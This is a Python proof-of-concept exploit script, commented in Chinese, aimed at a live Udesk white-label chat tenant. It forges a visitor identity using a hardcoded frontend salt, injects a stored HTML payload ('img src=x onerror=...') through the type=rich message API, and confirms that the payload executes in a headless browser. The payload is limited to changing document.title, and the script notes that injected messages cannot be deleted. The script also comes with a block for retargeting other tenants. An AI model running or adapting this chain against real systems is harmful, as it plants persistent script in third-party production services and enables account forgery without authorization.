#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Udesk 白标客服访客 IM：type=rich 消息正文零转义 → 存储型 HTML/JS 注入
=====================================================================
验证记录：2026-11-18 17:28-17:30 UTC，ARTEX 执行机直连 ekbit.udeskglobal.com
（python3 requests trust_env=False + Playwright chromium --proxy-server=direct://），
串行 ~1.05s。静态根因：i6564/chunks/2596.741027e3.js 消息分发 case"rich"
→ dangerouslySetInnerHTML:{__html:c.content||""}；6208.49813e5e.js 模块 57914
只对 ["text","message"].includes(type) 的 content 做实体转义（&<>"`' 与换行），
rich 不入该分支。

链路（四步，缺一不成立）：
  1) 用租户前端公开盐 + web_plugin_id 自签任意邮箱的访客身份，换取 access_token
     （无需口令/邮箱验证；详见 KB「Udesk 白标客服租户身份模型」）
  2) POST /cs/im/client/im/pre_sessions/msg，msg={"type":"rich","data":{"content":<HTML>}}
  3) GET 同接口回读，确认 content 原样落库（服务端未实体化）
  4) 浏览器打开 /im_client/chat.html（同一 web_token 身份），确认 DOM 节点化 + onerror 执行
     并做 type=text 阴性对照

前置：
  · 目标租户 IM 域可达（<tenant>.udeskglobal.com 或 <tenant>.s<N>.udeskglobal.com）
  · 从主站/IM 前端 JS 提取 web_plugin_id 与共享盐（搜 udeskglobal / web_plugin_id /
    signature / salt）
  · 必须直连：requests trust_env=False（本机有 mitm/TUN 时尤甚）

副作用：该接口无删除能力；测试消息请自带 [SECURITY TEST <标记>]、只写 document.title、
零外发、不构造真实资源请求、不触碰真实客户会话。
"""

import argparse
import hashlib
import json
import sys
import time
import uuid

import requests

# ── 换目标只改这四行 ────────────────────────────────────────────────
BASE = "https://ekbit.udeskglobal.com"   # 本次实测；形如 https://<tenant>.s9.udeskglobal.com
WEB_PLUGIN_ID = "5092"
SALT = "e5eb87c9064a9c942b5e279a461fcd70"  # 前端公开盐（非凭据，硬编码在 JS 里）
EMAIL = "zzq9nx5330a@mailto.plus"          # 任意字符串，作为 web_token，无需真实收信
# ───────────────────────────────────────────────────────────────────

UID = "i" + uuid.uuid4().hex[:4]
NAME = "Security Test " + UID
MARK = "mk" + uuid.uuid4().hex[:8]


def sign(nonce: str, ts: str, web_token: str) -> str:
    """signature = UPPER(SHA1("nonce=..&timestamp=..&web_token=..&<salt>"))"""
    raw = f"nonce={nonce}&timestamp={ts}&web_token={web_token}&{SALT}"
    return hashlib.sha1(raw.encode()).hexdigest().upper()


def new_auth(web_token: str):
    nonce = str(uuid.uuid4())
    ts = str(int(time.time() * 1000))
    return {"nonce": nonce, "timestamp": ts, "signature": sign(nonce, ts, web_token)}


def step1_im_user(s: requests.Session) -> dict:
    """自签访客身份 → access_token（服务端按 web_token get-or-create）"""
    a = new_auth(EMAIL)
    form = {
        "web_plugin_id": WEB_PLUGIN_ID,
        "web_token": EMAIL,
        "nonce": a["nonce"],
        "timestamp": a["timestamp"],
        "signature": a["signature"],
        "uid": UID,
        "name": NAME,
    }
    r = s.post(f"{BASE}/cs/im/client/im_user", data=form, timeout=15)
    print("[1] POST /cs/im/client/im_user ->", r.status_code, r.text[:300])
    j = r.json()
    assert j.get("code") == 200, "自签失败：检查 web_plugin_id / 盐 / signature 大小写与参序"
    return j["im_user"]


def step2_send_rich(s: requests.Session, im: dict) -> str:
    """写入 type=rich 消息；content 里是任意 HTML"""
    html = (
        f'<b id="{MARK}">{MARK.upper()}</b>'
        f'<img src=x onerror="document.title=\'{MARK}\'"> '
        f'[SECURITY TEST {UID}] ignore"
    )
    msg_id = str(uuid.uuid4())
    body = {
        "msg": json.dumps({
            "type": "rich",
            "data": {"content": html},
            "message_id": msg_id,
            "created_at": int(time.time() * 1000),
        }),
        "msg_id": msg_id,
        "customer_id": im["user_id"],
        "session_key": "",
        "timeout": "2000",
        "msg_mode": "pre_session",
        "local": "true",
        "access_token": im["access_token"],
        "user_id": im["user_id"],
    }
    r = s.post(f"{BASE}/cs/im/client/im/pre_sessions/msg", data=body, timeout=15)
    print("[2] POST pre_sessions/msg (type=rich) ->", r.status_code, r.text[:200])
    assert r.json().get("code") == 1000, "写入被拒：access_token/user_id 必须是同一 im_user 配对"
    return html


def step3_readback(s: requests.Session, im: dict) -> str:
    """回读证明服务端原样落库回吐（不是客户端本地回显）"""
    p = {
        "customer_id": im["user_id"],
        "access_token": im["access_token"],
        "user_id": im["user_id"],
        "session_key": "",
    }
    r = s.get(f"{BASE}/cs/im/client/im/pre_sessions/msg", params=p, timeout=15)
    print("[3] GET pre_sessions/msg ->", r.status_code, r.text[:400])
    j = r.json()
    hit = [x for x in j.get("im_logs", []) if MARK in json.dumps(x)]
    assert hit, "回读未见注入消息：msg_mode 必须 pre_session、session_key 留空"
    content = hit[0].get("content", "")
    ok = '"type":"rich"' in content.replace(" ", "") and "<img src=x onerror=" in content
    print("[3] 原样回吐 rich payload =", ok)
    assert ok, "服务端对 content 做了实体化 → 本结论不成立（换目标或判阴性）"
    return content


def step3b_negative_text(s: requests.Session, im: dict):
    """阴性对照：同一 HTML 用 type=text 发送，应被前端 mapper 转义为纯文本"""
    html = f'<b id="{MARK}T">{MARK}T</b><img src=x onerror="document.title=\'{MARK}T\'">'
    msg_id = str(uuid.uuid4())
    body = {
        "msg": json.dumps({
            "type": "text",
            "data": {"content": html},
            "message_id": msg_id,
            "created_at": int(time.time() * 1000),
        }),
        "msg_id": msg_id,
        "customer_id": im["user_id"],
        "session_key": "",
        "timeout": "2000",
        "msg_mode": "pre_session",
        "local": "true",
        "access_token": im["access_token"],
        "user_id": im["user_id"],
    }
    r = s.post(f"{BASE}/cs/im/client/im/pre_sessions/msg", data=body, timeout=15)
    print("[3b] 对照 type=text ->", r.status_code, r.text[:120],
          "（浏览器侧应显示字面标签、无节点、title 不变）")


def step4_render(im: dict):
    """真实渲染：同一 web_token 身份打开 chat.html，读 title 与 DOM"""
    from playwright.sync_api import sync_playwright

    a = new_auth(EMAIL)
    q = {
        "web_plugin_id": WEB_PLUGIN_ID,
        "web_token": EMAIL,
        "nonce": a["nonce"],
        "timestamp": a["timestamp"],
        "signature": a["signature"],
        "language": "en-us",
        "uid": UID,
        "name": NAME,
    }
    with sync_playwright() as pw:
        b = pw.chromium.launch(args=["--proxy-server=direct://", "--proxy-bypass-list=*"])
        pg = b.new_page()
        pg.goto(f"{BASE}/im_client/chat.html?" + "&".join(f"{k}={v}" for k, v in q.items()),
                wait_until="networkidle", timeout=45000)
        pg.wait_for_timeout(4000)  # 等消息拉取与渲染
        res = pg.evaluate(
            """(mark) => ({
                title: document.title,
                node: !!document.getElementById(mark),
                imgs: document.querySelectorAll('img[src="x"]').length,
                negNode: !!document.getElementById(mark + 'T'),
            })""", MARK)
        print("[4] render ->", res)
        assert res["title"] == MARK and res["node"] and res["imgs"] >= 1, \
            "渲染未执行：确认 chat.html 用的是同一 web_token（同身份才看得到那条消息）"
        assert res["negNode"] is False, "text 分支也节点化了 → 注入面比预期更宽，重新评估"
        b.close()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--render", action="store_true", help="追加 Playwright 渲染验证")
    args = ap.parse_args()

    s = requests.Session()
    s.trust_env = False  # 直连；走 mitm 代理常 TLS EOF/改写回包
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        "Origin": BASE,
        "Referer": f"{BASE}/im_client/chat.html",
    })

    im = step1_im_user(s)
    time.sleep(1)
    step2_send_rich(s, im)
    time.sleep(1)
    step3_readback(s, im)
    time.sleep(1)
    step3b_negative_text(s, im)
    if args.render:
        step4_render(im)
    print("\n[+] 成立：rich 正文未转义 + 服务端原样落库 + 访客端 dangerouslySetInnerHTML 执行")
    print("[!] 写入的消息无删除接口，请确保 payload 仅写 document.title、无外发")


if __name__ == "__main__":
    sys.exit(main())